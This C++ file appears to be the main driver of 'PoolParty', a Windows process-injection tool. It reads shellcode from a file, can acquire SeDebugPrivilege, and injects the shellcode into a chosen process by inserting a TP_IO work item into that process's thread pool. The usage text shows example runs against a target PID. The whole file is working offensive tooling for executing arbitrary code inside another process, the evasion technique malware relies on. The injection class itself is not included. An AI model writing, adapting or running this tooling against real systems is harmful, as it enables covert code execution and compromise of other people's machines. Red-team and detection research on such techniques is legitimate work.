#include "PoolParty.hpp"
#include <iostream>
#include <fstream>


bool ReadShellcodeFromFile(const std::string& path, std::unique_ptr<unsigned char[]>& buffer, size_t& size)
{
	std::ifstream file(path, std::ios::binary | std::ios::ate);
	if (!file) {
		std::cerr << "[!] Failed to open shellcode file: " << path << std::endl;
		return false;
	}

	size = static_cast<size_t>(file.tellg());
	buffer = std::make_unique<unsigned char[]>(size);

	file.seekg(0, std::ios::beg);
	if (!file.read(reinterpret_cast<char*>(buffer.get()), size)) {
		std::cerr << "[!] Failed to read shellcode file: " << path << std::endl;
		return false;
	}

	BOOST_LOG_TRIVIAL(info) << "Loaded shellcode (" << size << " bytes) from: " << path;
	return true;
}

void PrintUsage()
{
	std::cout << "usage: PoolParty.exe -P <TARGET PID> -F <SHELLCODE FILE>" << std::endl << std::endl <<
		"VARIANT:" << std::endl <<
		"------" << std::endl << std::endl <<
		"(RemoteTpIoInsertion) " << std::endl << "\t+ Insert TP_IO work item to the target process's thread pool" << std::endl << std::endl <<
		"EXAMPLES:" << std::endl <<
		"------" << std::endl << std::endl <<
		"RemoteTpIoInsertion against pid 1234 " << std::endl << "\t>>PoolParty.exe -P 1234 -F test.bin" << std::endl << std::endl <<
		"RemoteTpIoInsertion against pid 1234 with debug privileges" << std::endl << "\t>>PoolParty.exe -P 1234 -D -F test.bin" << std::endl << std::endl;
}

POOL_PARTY_CMD_ARGS ParseArgs(int argc, char** argv) {
	if (argc < 5) {
		PrintUsage();
		throw std::runtime_error("Too few arguments supplied ");
	}

	POOL_PARTY_CMD_ARGS CmdArgs = { 0 };

	std::vector<std::string> args(argv + 1, argv + argc);
	for (auto i = 0; i < args.size(); i++)
	{
		auto CmdArg = args.at(i);

		if (CmdArg == "-P" || CmdArg == "--target-pid") 
		{
			CmdArgs.TargetPid = stoi(args.at(++i));
			continue;
		}
		if (CmdArg == "-D" || CmdArg == "--debug-privilege")
		{
			CmdArgs.bDebugPrivilege = TRUE;
			continue;
		}
		if (CmdArg == "-F" || CmdArg == "--shellcode-file") {
			CmdArgs.ShellcodeFilePath = args.at(++i);
			continue;
		}
		PrintUsage();
		throw std::runtime_error((boost::format("Invalid option: %s") % CmdArg).str());
	}

	return CmdArgs;
}

void InitLogging() 
{
	logging::add_console_log(
		std::cout,
		keywords::format =
		(
			logging::expressions::stream
			<< "[" << logging::expressions::attr<logging::trivial::severity_level>("Severity")
			<< "]    " << logging::expressions::smessage
		)
	);

	logging::core::get()->set_filter(logging::trivial::severity >= logging::trivial::info);
}


int main(int argc, char** argv)
{
	InitLogging();

	try 
	{
		const auto CmdArgs = ParseArgs(argc, argv);

		std::unique_ptr<unsigned char[]> shellcode;
		size_t shellcodeSize = 0;

		if (!CmdArgs.ShellcodeFilePath.empty()) {
			if (!ReadShellcodeFromFile(CmdArgs.ShellcodeFilePath, shellcode, shellcodeSize)) {
				throw std::runtime_error("[-] Could not load shellcode from file.");
			}
		}
		else {
			throw std::runtime_error("[-] Shellcode file path must be provided with -F option.");
		}


		if (CmdArgs.bDebugPrivilege)
		{
			w_RtlAdjustPrivilege(SeDebugPrivilege, TRUE, FALSE);
			BOOST_LOG_TRIVIAL(info) << "Retrieved SeDebugPrivilege successfully";
		}

		const auto Injector = std::make_unique<RemoteTpIoInsertion>(CmdArgs.TargetPid, shellcode.get(), shellcodeSize);
		Injector->Inject();
	}
	catch (const std::exception& ex) 
	{
		BOOST_LOG_TRIVIAL(error) << ex.what();
		return 0;
	}
	
	return 1;
}
